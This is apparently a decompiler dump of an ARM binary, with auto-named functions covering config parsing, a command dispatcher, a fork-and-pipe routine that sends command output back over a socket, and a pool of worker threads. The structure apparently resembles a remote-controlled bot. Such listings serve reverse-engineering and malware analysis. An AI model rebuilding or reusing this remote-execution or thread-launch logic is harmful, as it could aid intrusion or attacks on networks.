      uVar5 = (uint)(byte)(*(byte *)((int)param_1 + uVar3 + 3) ^ local_48._1_1_ |
                           *(byte *)((int)param_1 + uVar3 + 4) ^ local_48._2_1_ |
                           (byte)local_48 ^ *(byte *)((int)param_1 + iVar4) |
                           *(byte *)((int)param_1 + uVar3 + 5) ^ local_48._3_1_ |
                           *(byte *)((int)param_1 + uVar3 + 6) ^ (byte)local_44 |
                           *(byte *)((int)param_1 + uVar3 + 7) ^ local_44._1_1_ |
                           *(byte *)((int)param_1 + uVar3 + 8) ^ local_44._2_1_ |
                           *(byte *)((int)param_1 + uVar3 + 9) ^ local_44._3_1_ |
                           *(byte *)((int)param_1 + uVar3 + 10) ^ (byte)local_40 |
                           *(byte *)((int)param_1 + uVar3 + 0xb) ^ local_40._1_1_ |
                           *(byte *)((int)param_1 + uVar3 + 0xc) ^ local_40._2_1_ |
                           *(byte *)((int)param_1 + uVar3 + 0xd) ^ local_40._3_1_ |
                           *(byte *)((int)param_1 + uVar3 + 0xe) ^ (byte)local_3c |
                           *(byte *)((int)param_1 + uVar3 + 0xf) ^ local_3c._1_1_ |
                           *(byte *)((int)param_1 + uVar3 + 0x10) ^ local_3c._2_1_ |
                          *(byte *)((int)param_1 + uVar3 + 0x11) ^ local_3c._3_1_);
    }
    if (uVar5 == 0) {
      FUN_0001b358(auStack_38,&local_54,param_1 + 1,param_3,uVar3);
      *(undefined1 *)(param_3 + (uVar2 | uVar1 & 0xffff)) = 0;
      return 0;
    }
  }
  return 0xffffffff;
}

// ---------------------------------------------------------
// Function: FUN_0001ca7c @ 0001ca7c
// ---------------------------------------------------------

void FUN_0001ca7c(int param_1,int *param_2)

{
  char cVar1;
  byte bVar2;
  ulonglong uVar3;
  int iVar4;
  int iVar5;
  byte *pbVar6;
  uint uVar7;
  int iVar8;
  ushort uVar9;
  int iVar10;
  int iVar11;
  uint *puVar12;
  byte *pbVar13;
  
  FUN_0004acb0(param_2,0,DAT_0001ce74);
  param_2[2] = 0x20;
  *param_2 = 0x20;
  param_2[1] = 0x20;
  param_2[0x49c] = 0x10;
  param_2[0x45a] = 1;
  iVar10 = *(int *)(param_1 + 0x10);
  if (iVar10 < 1) {
    iVar10 = 0x20;
  }
  else {
    param_2[2] = iVar10;
    *param_2 = iVar10;
    param_2[1] = iVar10;
    param_2[0x42e] = 1;
  }
  if (0 < *(int *)(param_1 + 0x54)) {
    iVar10 = *(int *)(param_1 + 0x54);
  }
  param_2[2] = iVar10;
  if (0 < *(int *)(param_1 + 0x14)) {
    param_2[3] = *(int *)(param_1 + 0x14);
  }
  if (0 < *(int *)(param_1 + 0x18)) {
    param_2[0x4b0] = *(int *)(param_1 + 0x18);
  }
  if (0 < *(int *)(param_1 + 0x1c)) {
    param_2[4] = *(int *)(param_1 + 0x1c);
  }
  if (0 < *(int *)(param_1 + 0x20)) {
    param_2[5] = *(int *)(param_1 + 0x20);
  }
  if (0 < *(int *)(param_1 + 0x24)) {
    param_2[6] = *(int *)(param_1 + 0x24);
  }
  if (0 < *(int *)(param_1 + 0x28)) {
    param_2[7] = *(int *)(param_1 + 0x28);
    param_2[0x430] = 1;
  }
  if (0 < *(int *)(param_1 + 0x2c)) {
    param_2[0x4b6] = *(int *)(param_1 + 0x2c);
  }
  if (0 < *(int *)(param_1 + 0x30)) {
    param_2[0x4b5] = *(int *)(param_1 + 0x30);
  }
  if (0 < *(int *)(param_1 + 0x34)) {
    param_2[8] = *(int *)(param_1 + 0x34);
  }
  iVar10 = *(int *)(param_1 + 0x38);
  if (iVar10 < 1) {
    iVar10 = 1;
  }
  param_2[0x45a] = iVar10;
  iVar10 = *(int *)(param_1 + 0x3c);
  if (iVar10 < 1) {
    iVar10 = 0x10;
  }
  param_2[0x49c] = iVar10;
  iVar10 = *(int *)(param_1 + 0x44);
  if (0 < iVar10) {
    param_2[0x42b] = iVar10;
    iVar8 = *(int *)(param_1 + 0x48);
    if (*(int *)(param_1 + 0x48) < 1) {
      iVar8 = iVar10;
    }
    param_2[0x42c] = iVar8;
    param_2[0x42f] = 1;
  }
  if (0 < *(int *)(param_1 + 0x4c)) {
    param_2[0x4b4] = *(int *)(param_1 + 0x4c);
  }
  if (*(int *)(param_1 + 0x40) - 1U < 0x20) {
    *(int *)(DAT_0001ce7c + 0x1ce50) = *(int *)(param_1 + 0x40);
  }
  uVar9 = *(ushort *)(param_1 + 0xc);
  if ((uVar9 & 1) != 0) {
    param_2[0x49d] = 1;
    uVar9 = *(ushort *)(param_1 + 0xc);
  }
  if ((uVar9 & 2) != 0) {
    param_2[0x49e] = 1;
    uVar9 = *(ushort *)(param_1 + 0xc);
  }
  if ((uVar9 & 4) != 0) {
    param_2[0x4b3] = 1;
    uVar9 = *(ushort *)(param_1 + 0xc);
  }
  if ((uVar9 & 8) != 0) {
    param_2[0x45b] = 1;
    uVar9 = *(ushort *)(param_1 + 0xc);
  }
  if ((uVar9 & 0x10) != 0) {
    param_2[0x4b1] = 1;
    uVar9 = *(ushort *)(param_1 + 0xc);
  }
  if ((uVar9 & 0x20) != 0) {
    param_2[0x4b2] = 1;
  }
  iVar10 = *(int *)(param_1 + 0x1160);
  if (1 < iVar10) {
    iVar8 = 0;
LAB_0001cc48:
    do {
      cVar1 = *(char *)(param_1 + iVar8 + 0x1060);
      bVar2 = *(byte *)(param_1 + iVar8 + 0x1061);
      uVar7 = (uint)bVar2;
      if ((cVar1 == '\0' && bVar2 == 0) || (iVar11 = uVar7 + 2 + iVar8, iVar10 < iVar11)) break;
      pbVar6 = (byte *)(param_1 + iVar8 + 0x1062);
      iVar8 = iVar11;
      if (cVar1 == '\x01') {
        if (bVar2 >> 2 != 0) {
          iVar4 = param_2[0x4af];
          iVar10 = iVar4;
          puVar12 = (uint *)(param_2 + iVar4 + 0x49f);
          do {
            iVar5 = iVar10 + 1;
            if (0xf < iVar10) break;
            *puVar12 = (uint)pbVar6[1] << 0x10 | (uint)*pbVar6 << 0x18 | (uint)pbVar6[3] |
                       (uint)pbVar6[2] << 8;
            pbVar6 = pbVar6 + 4;
            param_2[0x4af] = iVar5;
            iVar10 = iVar5;
            puVar12 = puVar12 + 1;
          } while (iVar5 != (uint)(bVar2 >> 2) + iVar4);
        }
      }
      else if (cVar1 == '\x02') {
        uVar3 = (ulonglong)DAT_0001ce78;
        if (4 < uVar7) {
          iVar4 = param_2[0x459];
          iVar10 = iVar4;
          pbVar13 = (byte *)((int)param_2 + iVar4 + 0x1144);
          puVar12 = (uint *)(param_2 + iVar4 + 0x431);
          do {
            iVar5 = iVar10 + 1;
            if (0x1f < iVar10) break;
            *puVar12 = (uint)pbVar6[1] << 0x10 | (uint)*pbVar6 << 0x18 | (uint)pbVar6[3] |
                       (uint)pbVar6[2] << 8;
            *pbVar13 = pbVar6[4];
            pbVar6 = pbVar6 + 5;
            param_2[0x459] = iVar5;
            iVar10 = iVar5;
            pbVar13 = pbVar13 + 1;
            puVar12 = puVar12 + 1;
          } while (iVar5 != (uint)(uVar3 * uVar7 >> 0x22) + iVar4);
        }
      }
      else {
        if (cVar1 == '\x03') {
          if (uVar7 == 0xff) {
            uVar7 = 0xfe;
          }
          FUN_0004a5cc(param_2 + 0x45c);
          *(undefined1 *)((int)param_2 + uVar7 + 0x1170) = 0;
          iVar10 = *(int *)(param_1 + 0x1160);
          if (iVar10 < iVar11 + 2) break;
          goto LAB_0001cc48;
        }
        if (cVar1 == '\x04') {
          if (uVar7 == 0xff) {
            uVar7 = 0xfe;
          }
          if (param_2[0x8b7] < 0x10) {
            FUN_0004a5cc(param_2 + param_2[0x8b7] * 0x40 + 0x4b7,pbVar6,uVar7);
            iVar10 = param_2[0x8b7];
            *(undefined1 *)((int)param_2 + uVar7 + iVar10 * 0x100 + 0x12dc) = 0;
            param_2[0x8b7] = iVar10 + 1;
          }
        }
      }
      iVar10 = *(int *)(param_1 + 0x1160);
    } while (iVar11 + 2 <= iVar10);
  }
  if (0 < *(int *)(param_1 + 0x105c)) {
    FUN_0004a5cc(param_2 + 9,param_1 + 0x5c);
    iVar10 = *(int *)(param_1 + 0x105c);
    param_2[0x409] = iVar10;
    param_2[0x40a] = iVar10;
    param_2[0x42a] = 1;
    param_2[0x42d] = 1;
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001ce80 @ 0001ce80
// ---------------------------------------------------------

undefined4 FUN_0001ce80(undefined4 *param_1)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  
  FUN_0004d92c(10);
  uVar1 = FUN_0004d7e4(0);
  iVar4 = DAT_0001cef0 + 0x1cea4;
  iVar2 = FUN_0004d22c();
  iVar3 = FUN_0004d8b4();
  FUN_00048e10(uVar1 ^ iVar3 << 8 ^ iVar2 << 0x10);
  (*(code *)param_1[1])(*param_1);
  FUN_0004c794(iVar4);
  *(undefined4 *)(DAT_0001cef4 + 0x1cedc + param_1[2] * 4) = 0;
  FUN_0004cdb4(iVar4);
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0001cef8 @ 0001cef8
// ---------------------------------------------------------

void FUN_0001cef8(undefined4 param_1,int param_2,int param_3)

{
  int iVar1;
  uint uVar2;
  undefined1 *puVar3;
  int *piVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  longlong lVar10;
  undefined8 uVar11;
  undefined4 local_403c;
  undefined4 local_4038;
  int local_4034;
  undefined4 local_4030;
  undefined2 local_402c;
  ushort local_402a;
  undefined1 local_4028 [16388];
  
  local_403c = 0;
  iVar1 = FUN_0004d984(&local_4038);
  if (iVar1 != 0) {
    return;
  }
  iVar1 = FUN_00048f40();
  uVar7 = 0;
  if (iVar1 == 0) {
    FUN_0004d9fc(0,0);
    FUN_0004d850(local_4034,1);
    FUN_0004d850(local_4034,2);
    FUN_0004d814(local_4038);
    if (2 < param_2) {
      FUN_0004d814(param_2);
    }
    if (2 < local_4034) {
      FUN_0004d814();
    }
    FUN_00048e7c(DAT_0001d224 + 0x1d1b8,DAT_0001d220 + 0x1d1b4,DAT_0001d21c + 0x1d1b0,param_1,0);
    FUN_0004d80c(0x7f);
    goto LAB_0001d1c8;
  }
  FUN_0004d814(local_4034);
  if (iVar1 < 0) {
    FUN_0004d814(local_4038);
    return;
  }
  lVar10 = FUN_0004d7e4(0);
  local_4030 = local_4038;
  local_402c = 1;
  uVar8 = (uint)(lVar10 + 8);
  iVar9 = (int)((ulonglong)(lVar10 + 8) >> 0x20);
  do {
    while( true ) {
      uVar11 = FUN_0004d7e4(0);
      iVar6 = (int)((ulonglong)uVar11 >> 0x20);
      uVar2 = (uint)uVar11;
      if ((int)(iVar6 - (iVar9 + (uint)(uVar2 < uVar8))) < 0 ==
          (SBORROW4(iVar6,iVar9) != SBORROW4(iVar6 - iVar9,(uint)(uVar2 < uVar8))))
      goto LAB_0001cff4;
      iVar6 = (uVar8 - uVar2) * 1000;
      if (499 < iVar6) {
        iVar6 = 500;
      }
      iVar6 = FUN_000490fc(&local_4030,1,iVar6);
      if (iVar6 < 0) break;
      if (iVar6 == 0) {
        iVar5 = FUN_000490c8(iVar1,&local_403c,1);
        iVar6 = DAT_0001d218;
        uVar2 = DAT_0001d20c;
        if (iVar5 == iVar1) goto LAB_0001d0e4;
      }
      else if ((((local_402a & 0x11) == 0) ||
               (iVar6 = FUN_0004d998(local_4038,local_4028 + uVar7,0x3fff - uVar7), iVar6 < 1)) ||
              (uVar7 = uVar7 + iVar6, DAT_0001d20c < uVar7)) goto LAB_0001cff4;
    }
    piVar4 = (int *)FUN_00043ca4();
  } while (*piVar4 == 4);
LAB_0001cff4:
  FUN_0004d814(local_4038);
  iVar9 = FUN_000490c8(iVar1,&local_403c,1);
  if (iVar9 == 0) {
    FUN_00049304(-iVar1,9);
    FUN_00049304(iVar1,9);
  }
  FUN_000490c8(iVar1,&local_403c,0);
  goto LAB_0001d024;
  while (uVar7 = uVar7 + iVar1, uVar7 <= uVar2) {
LAB_0001d0e4:
    iVar1 = FUN_0004d998(local_4038,local_4028 + uVar7,iVar6 - uVar7);
    if (iVar1 < 1) break;
  }
  FUN_0004d814(local_4038);
LAB_0001d024:
  if (param_3 != 0) {
    return;
  }
  if (uVar7 == 0) {
    iVar1 = 2;
    uVar7 = 1;
    local_4028[0] = 10;
  }
  else {
    iVar1 = uVar7 + 1;
  }
  puVar3 = (undefined1 *)thunk_FUN_000459e4(iVar1);
  if (puVar3 != (undefined1 *)0x0) {
    *puVar3 = 0x1c;
    FUN_0004a5cc(puVar3 + 1,local_4028,uVar7);
    FUN_0004c794(DAT_0001d210 + 0x1d078);
    iVar1 = FUN_0001c3b0(param_2,puVar3,iVar1);
    if (iVar1 != 0) {
      FUN_00048c0c(param_2,local_4028,uVar7,0x4000);
    }
    FUN_0004cdb4(DAT_0001d214 + 0x1d09c);
    thunk_FUN_00044ac8(puVar3);
    return;
  }
LAB_0001d1c8:
  iVar1 = DAT_0001d228 + 0x1d1d4;
  FUN_0004c794(iVar1);
  FUN_00048c0c(param_2,local_4028,uVar7,0x4000);
  FUN_0004cdb4(iVar1);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001d22c @ 0001d22c
// ---------------------------------------------------------

undefined4 FUN_0001d22c(undefined4 *param_1)

{
  FUN_0001cef8(param_1[2],*param_1,param_1[1]);
  thunk_FUN_00044ac8(param_1[2]);
  thunk_FUN_00044ac8(param_1);
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0001d258 @ 0001d258
// ---------------------------------------------------------

void FUN_0001d258(int param_1,undefined4 *param_2,int *param_3,undefined4 *param_4,int *param_5)

{
  char cVar1;
  byte bVar2;
  undefined2 uVar3;
  undefined4 uVar4;
  int iVar5;
  byte *pbVar6;
  int iVar7;
  uint uVar8;
  int iVar9;
  
  uVar4 = FUN_00046a4c(*(undefined4 *)(param_1 + 4));
  *param_3 = 0;
  *param_2 = 0;
  param_2[1] = 0;
  param_2[2] = 0;
  param_2[3] = 0;
  *(undefined2 *)param_2 = 2;
  uVar3 = FUN_00046a70(*(undefined2 *)(param_1 + 8));
  param_2[1] = uVar4;
  *(undefined2 *)((int)param_2 + 2) = uVar3;
  *param_4 = uVar4;
  *param_5 = 1;
  if (*(int *)(param_1 + 0x58) - 1U < 0x20) {
    *param_3 = *(int *)(param_1 + 0x58);
  }
  iVar7 = *(int *)(param_1 + 0x1160);
  if (iVar7 < 2) {
    return;
  }
  iVar5 = 0;
  do {
    cVar1 = *(char *)(param_1 + iVar5 + 0x1060);
    bVar2 = *(byte *)(param_1 + iVar5 + 0x1061);
    if (cVar1 == '\0' && bVar2 == 0) {
      return;
    }
    iVar9 = bVar2 + 2 + iVar5;
    if (iVar7 < iVar9) {
      return;
    }
    if (cVar1 == '\x01') {
      pbVar6 = (byte *)(param_1 + iVar5 + 0x1062);
      if (bVar2 >> 2 != 0) {
        iVar7 = *param_5;
        uVar8 = 0;
        do {
          uVar8 = uVar8 + 1;
          if (0xf < iVar7) break;
          param_4[iVar7] =
               (uint)pbVar6[1] << 0x10 | (uint)*pbVar6 << 0x18 | (uint)pbVar6[3] |
               (uint)pbVar6[2] << 8;
          iVar7 = *param_5 + 1;
          pbVar6 = pbVar6 + 4;
          *param_5 = iVar7;
        } while (bVar2 >> 2 != uVar8);
      }
    }
    iVar7 = *(int *)(param_1 + 0x1160);
    iVar5 = iVar9;
    if (iVar7 < iVar9 + 2) {
      return;
    }
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_0001d394 @ 0001d394
// ---------------------------------------------------------

void FUN_0001d394(int param_1,undefined4 param_2,int param_3)

{
  int iVar1;
  int iVar2;
  int *piVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  int iVar8;
  undefined1 auStack_4c [40];
  
  iVar8 = *(int *)(DAT_0001d528 + 0x1d3a8);
  if (iVar8 < 1) {
    iVar8 = FUN_00043700(0x54);
    if (7 < iVar8) {
      iVar8 = 8;
    }
    if (iVar8 < 2) {
      iVar8 = 2;
    }
  }
  else if (0x1f < iVar8) {
    iVar8 = 0x20;
  }
  if (param_3 == 0) {
    if ((*(int *)(param_1 + 0x13d0) != 0) && (*(int *)(DAT_0001d52c + 0x1d3e4) < 1)) {
      iVar8 = 1;
    }
    iVar1 = *(int *)(param_1 + 0x13b4);
    if (0 < iVar1) {
      if (iVar1 < iVar8) {
        *(undefined4 *)(param_1 + 0x13b4) = 1;
        iVar8 = iVar1;
      }
      else {
        iVar1 = FUN_00042404(iVar1,iVar8);
        if (iVar1 < 1) {
          iVar1 = 1;
        }
        *(int *)(param_1 + 0x13b4) = iVar1;
      }
    }
  }
  *(int *)(DAT_0001d530 + 0x1d41c) = param_1;
  FUN_0004bafc(auStack_4c);
  FUN_0004bb48(auStack_4c,0x100000);
  iVar1 = DAT_0001d538;
  FUN_0004c794(DAT_0001d534 + 0x1d440);
  iVar6 = 0;
  iVar7 = DAT_0001d53c + 0x1d45c;
  do {
    iVar5 = 0;
    piVar3 = (int *)(DAT_0001d544 + 0x1d470);
    while (*piVar3 != 0) {
      iVar5 = iVar5 + 1;
      piVar3 = piVar3 + 1;
      if (iVar5 == 0x20) goto LAB_0001d4d0;
    }
    iVar4 = iVar7 + iVar5 * 0xc;
    iVar2 = DAT_0001d548 + 0x1d4a0;
    *(undefined4 *)(iVar1 + 0x1d458 + iVar5 * 4) = 1;
    *(int *)(iVar7 + iVar5 * 0xc) = param_1;
    *(undefined4 *)(iVar4 + 4) = param_2;
    *(int *)(iVar4 + 8) = iVar5;
    iVar2 = FUN_0004c0b8(iVar2 + iVar5 * 4);
    if (iVar2 != 0) {
      *(undefined4 *)(iVar1 + 0x1d458 + iVar5 * 4) = 0;
    }
    iVar6 = iVar6 + 1;
  } while (iVar6 != iVar8);
LAB_0001d4d0:
  FUN_0004cdb4(DAT_0001d54c + 0x1d4e0);
  FUN_0004baf4(auStack_4c);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001d550 @ 0001d550
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

void FUN_0001d550(byte *param_1,undefined4 param_2)

{
  ushort uVar1;
  undefined1 uVar2;
  int iVar3;
  undefined4 uVar4;
  int *piVar5;
  int iVar6;
  int extraout_r1;
  undefined1 *puVar7;
  int iVar8;
  uint uVar9;
  int iVar10;
  uint uVar11;
  int iVar12;
  int *piVar13;
  undefined4 *puVar14;
  int iVar15;
  int local_238c;
  int local_2388;
  int local_2380;
  int local_2378;
  undefined4 local_2374;
  undefined4 local_2370;
  undefined4 local_236c;
  undefined4 uStack_2368;
  undefined4 uStack_2364;
  undefined4 local_2360;
  undefined4 uStack_235c;
  undefined4 uStack_2358;
  undefined4 uStack_2354;
  undefined1 auStack_2350 [64];
  undefined2 local_2310 [2];
  undefined2 local_230c;
  undefined2 local_2308;
  undefined2 local_2304;
  undefined1 local_2300;
  undefined4 local_22f0;
  undefined1 auStack_22ec [4096];
  int local_12ec;
  undefined4 local_12e8 [32];
  int local_1268;
  undefined4 local_1264;
  undefined4 local_1260;
  int local_125c;
  undefined4 local_1258;
  undefined1 auStack_124c [128];
  undefined1 auStack_11cc [32];
  int local_11ac;
  undefined4 local_11a8;
  undefined4 local_11a4;
  int local_10a0;
  undefined4 local_109c;
  undefined4 local_1098;
  undefined1 auStack_1094 [64];
  int local_1054;
  undefined2 local_1050;
  undefined4 local_104c;
  undefined4 local_1048;
  undefined4 local_1044;
  undefined4 local_1040;
  undefined4 local_103c;
  undefined4 local_1038;
  undefined1 auStack_1034 [4104];
  
  uVar9 = 0;
  uVar11 = *param_1 - 0x10;
  local_2378 = 0;
  local_2374 = 0;
  if (uVar11 < 5) {
    local_238c = uVar11 * 8;
    iVar8 = DAT_0001d998 + 0x1d5a4 + uVar11 * 0x23dc;
    local_2388 = uVar11 * 0x23dc;
    local_2380 = local_2388 + 0x13dc;
    uVar9 = uVar11;
  }
  else {
    local_2380 = DAT_0001d9ac;
    iVar8 = DAT_0001d9b0 + 0x1d870;
    local_2388 = 0;
    local_238c = 0;
  }
  FUN_0001ca7c(param_1,local_2310);
  FUN_0001d258(param_1,&local_2370,&local_2374,auStack_2350,&local_2378);
  iVar3 = local_2378;
  FUN_0004a5cc(auStack_1094,auStack_2350,local_2378 << 2);
  uVar1 = *(ushort *)(param_1 + 10);
  local_2360 = local_2370;
  uStack_235c = local_236c;
  uStack_2358 = uStack_2368;
  uStack_2354 = uStack_2364;
  uVar2 = (undefined1)local_2374;
  local_1054 = iVar3;
  FUN_0004acb0(iVar8,0,DAT_0001d99c);
  iVar12 = DAT_0001d9a0 + 0x1d658;
  puVar14 = (undefined4 *)(iVar12 + (local_238c + uVar9) * 0x3fc);
  puVar14[4] = (uint)uVar1;
  *(undefined2 *)(puVar14 + 6) = local_230c;
  *(undefined2 *)((int)puVar14 + 0x1a) = local_2308;
  puVar14[7] = local_1258;
  *(undefined2 *)(puVar14 + 8) = local_2304;
  *(undefined1 *)((int)puVar14 + 0x22) = local_2300;
  *(undefined2 *)((int)puVar14 + 0x16) = local_2310[0];
  *(undefined1 *)(puVar14 + 5) = 1;
  iVar15 = (local_238c + uVar9) * 0x3fc + 0x1100;
  puVar14[9] = local_236c;
  *puVar14 = local_2360;
  puVar14[1] = uStack_235c;
  puVar14[2] = uStack_2358;
  puVar14[3] = uStack_2354;
  *(undefined1 *)(puVar14 + 10) = uVar2;
  *(undefined4 *)(iVar12 + iVar15) = local_1264;
  *(undefined4 *)(iVar15 + iVar12 + 4) = local_1260;
  puVar14[0x46a] = local_11ac;
  if (0 < local_11ac) {
    FUN_0004a5cc(iVar12 + local_2388 + 0x1108,auStack_124c,local_11ac << 2);
    FUN_0004a5cc(iVar12 + local_2388 + 0x1188,auStack_11cc,local_11ac);
  }
  if (local_125c != 0) {
    iVar6 = DAT_0001d9b4 + 0x1d894;
    iVar10 = local_2388 + 0x29 + iVar6;
    puVar7 = auStack_22ec;
    FUN_0004a5cc(iVar10,puVar7,local_12ec);
    iVar12 = local_1268;
    iVar15 = iVar6 + (local_238c + uVar9) * 0x3fc;
    *(int *)(iVar15 + 0x102c) = local_12ec;
    *(int *)(iVar15 + 0x10b0) = local_1268;
    if ((0 < local_1268) &&
       (FUN_0004a5cc(iVar6 + local_2388 + 0x1030,local_12e8,local_1268 << 2), iVar12 != 1)) {
      uVar4 = FUN_00048e30();
      FUN_00042624(uVar4,local_1268);
      if (0 < extraout_r1) {
        piVar13 = &local_12ec;
        piVar5 = piVar13 + extraout_r1;
        iVar3 = 0;
        do {
          piVar13 = piVar13 + 1;
          iVar3 = iVar3 + *piVar13;
        } while (piVar5 != piVar13);
        puVar7 = auStack_22ec + iVar3;
      }
      uVar4 = local_12e8[extraout_r1];
      FUN_0004a5cc(iVar10,puVar7,uVar4);
      iVar3 = DAT_0001d9b8 + 0x1d970 + (local_238c + uVar9) * 0x3fc;
      *(undefined4 *)(iVar3 + 0x102c) = uVar4;
      *(undefined4 *)(iVar3 + 0x1030) = uVar4;
      *(undefined4 *)(iVar3 + 0x10b0) = 1;
      iVar3 = local_1054;
    }
  }
  iVar15 = DAT_0001d9a4 + 0x1d73c;
  iVar12 = (local_238c + uVar9) * 0x3fc;
  iVar10 = iVar15 + (local_238c + uVar9) * 0x3fc;
  if (local_10a0 < 1) {
    local_10a0 = 0x100;
  }
  *(int *)(iVar10 + 0x13b4) = local_10a0;
  *(undefined4 *)(iVar10 + 0x13bc) = local_109c;
  *(undefined4 *)(iVar10 + 0x10b4) = local_1098;
  *(undefined2 *)(iVar10 + 0x13c0) = local_1050;
  iVar6 = iVar12 + 0x13c0 + iVar15;
  *(undefined4 *)(iVar6 + 4) = local_104c;
  *(undefined4 *)(iVar6 + 8) = local_1048;
  *(undefined4 *)(iVar6 + 0xc) = local_1044;
  *(undefined4 *)(iVar6 + 0x10) = local_1040;
  iVar12 = iVar12 + iVar15;
  *(undefined4 *)(iVar12 + 0x13ac) = local_11a8;
  *(undefined4 *)(iVar12 + 0x13b0) = local_11a4;
  *(int *)(iVar10 + 0x10f8) = iVar3;
  *(undefined4 *)(iVar10 + 0x10fc) = local_22f0;
  if (0 < iVar3) {
    FUN_0004a5cc(iVar15 + local_2388 + 0x10b8,auStack_1094,iVar3 << 2);
  }
  iVar3 = DAT_0001d9a8 + 0x1d810;
  iVar12 = (local_238c + uVar9) * 0x3fc + 0x13d0 + iVar3;
  *(undefined4 *)(iVar12 + 8) = local_1038;
  *(undefined4 *)(iVar12 + 4) = local_103c;
  FUN_0004a5cc(iVar3 + local_2380,auStack_1034,0x1000);
  FUN_0001d394(iVar8,param_2,0);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001d9bc @ 0001d9bc
// ---------------------------------------------------------

undefined4 FUN_0001d9bc(void)

{
  int *piVar1;
  undefined4 uVar3;
  int *piVar2;
  
  FUN_0004c794(DAT_0001da08 + 0x1d9cc);
  piVar1 = (int *)(DAT_0001da0c + 0x1d9d8);
  do {
    piVar2 = piVar1 + 1;
    if (*piVar1 != 0) {
      uVar3 = 1;
      break;
    }
    uVar3 = 0;
    piVar1 = piVar2;
  } while (piVar2 != (int *)(DAT_0001da0c + 0x1da58));
  FUN_0004cdb4(DAT_0001da10 + 0x1da00);
  return uVar3;
}

// ---------------------------------------------------------
// Function: FUN_0001da14 @ 0001da14
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */
/* WARNING: Restarted to delay deadcode elimination for space: stack */

void FUN_0001da14(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  longlong lVar1;
  undefined1 uVar2;
  undefined2 uVar3;
  int iVar4;
  undefined4 *puVar5;
  int iVar6;
  undefined4 uVar7;
  uint uVar8;
  int extraout_r1;
  int extraout_r1_00;
  uint uVar9;
  int *piVar10;
  int *piVar11;
  int iVar12;
  uint *puVar13;
  int iVar14;
  int iVar15;
  bool bVar16;
  undefined8 uVar17;
  int local_359c;
  undefined4 local_3598;
  undefined4 local_3594;
  int local_3590;
  undefined4 uStack_358c;
  undefined4 uStack_3588;
  undefined4 local_3584;
  int local_3580;
  undefined4 local_357c;
  undefined4 local_3578;
  uint local_3574;
  int iStack_3570;
  undefined4 uStack_356c;
  undefined4 uStack_3568;
  byte local_3474 [4];
  int local_3470;
  short local_346c;
  ushort local_346a;
  int local_3458;
  int local_3448;
  int local_3444;
  int local_3438;
  undefined1 auStack_3418 [4096];
  uint local_2418;
  char local_2414 [256];
  int local_2314;
  uint local_2310;
  undefined4 local_230c;
  undefined4 local_2308;
  undefined2 local_2304;
  int local_2300;
  undefined2 local_22fc;
  undefined2 local_22f8;
  undefined4 local_22f0;
  undefined1 auStack_22ec [700];
  uint auStack_2030 [849];
  int local_12ec [33];
  int local_1268;
  undefined4 local_1264;
  undefined4 local_1260;
  int local_125c;
  undefined4 local_1258;
  undefined1 auStack_124c [128];
  undefined1 auStack_11cc [32];
  int local_11ac;
  undefined4 local_11a8;
  undefined4 local_11a4;
  char local_11a0 [256];
  int local_10a0;
  undefined4 local_109c;
  undefined4 local_1098;
  undefined4 local_1094 [16];
  int local_1054;
  undefined2 local_1050;
  undefined4 local_104c;
  undefined4 local_1048;
  undefined4 local_1044;
  undefined4 local_1040;
  int local_103c;
  int local_1038;
  undefined1 local_1034 [4096];
  int local_34;
  
  iVar4 = FUN_0002a804(param_1,param_2,local_3474);
  iVar12 = DAT_0001e924 + 0x1da48;
  if (iVar4 == 0) {
    return;
  }
  if (local_3474[0] < 0x19) {
    if (local_3474[0] < 0x10) goto LAB_0001da68;
  }
  else if (local_3474[0] != 0x1d) goto LAB_0001da68;
  iVar4 = FUN_000315bc();
  if (iVar4 != 0) {
    return;
  }
LAB_0001da68:
  iVar4 = DAT_0001e964;
  switch(local_3474[0]) {
  case 1:
    local_2310 = CONCAT31(local_2310._1_3_,0x50);
    iVar4 = FUN_0004d8a4();
    local_2310 = local_2310 & 0xff;
    local_230c = CONCAT31(local_230c._1_3_,iVar4 == 0);
    iVar4 = FUN_0001c3b0(param_3,&local_2310,5);
    if (iVar4 != 0) {
      FUN_00048d48(param_3,2);
    }
    break;
  case 2:
    break;
  case 3:
    iVar12 = 0;
    *(undefined1 *)(DAT_0001e960 + 0x1e1a4) = 0;
    iVar14 = DAT_0001e970;
    iVar15 = DAT_0001e968;
    iVar6 = *(int *)(iVar4 + 0x1e1a8);
    *(undefined1 *)(DAT_0001e96c + 0x1e1c4) = 0;
    *(undefined1 *)(iVar15 + 0x1e1c0) = 0;
    *(undefined1 *)(iVar14 + 0x1e1cc) = 0;
    *(undefined1 *)(iVar15 + 0x22978) = 0;
    *(undefined1 *)(iVar15 + 0x2059c) = 0;
    *(undefined1 *)(iVar15 + 0x24d54) = 0;
    *(undefined1 *)(iVar15 + 0x27130) = 0;
    iVar15 = DAT_0001e974;
    if (iVar6 != 0) {
      *(int *)(iVar4 + 0x1e1a8) = 0;
      FUN_0004c794(iVar15 + 0x1e1f8);
      piVar10 = (int *)(DAT_0001e978 + 0x1e204);
      puVar13 = (uint *)(DAT_0001e97c + 0x1e214);
      do {
        piVar10 = piVar10 + 1;
        if (*piVar10 != 0) {
          (&local_2310)[iVar12] = *puVar13;
          iVar12 = iVar12 + 1;
        }
        puVar13 = puVar13 + 1;
      } while ((int *)(DAT_0001e978 + 0x1e284) != piVar10);
      FUN_0004cdb4(DAT_0001e980 + 0x1e248);
      if (0 < iVar12) {
        iVar4 = 0;
        puVar13 = &local_2310;
        do {
          iVar4 = iVar4 + 1;
          FUN_0004c78c(*puVar13,0);
          puVar13 = puVar13 + 1;
        } while (iVar4 != iVar12);
      }
    }
    break;
  case 4:
    FUN_00030aec();
    break;
  case 5:
    if ((int)local_2418 < 0x10) {
      uVar8 = local_2418;
      if ((int)local_2418 < 1) {
        return;
      }
    }
    else {
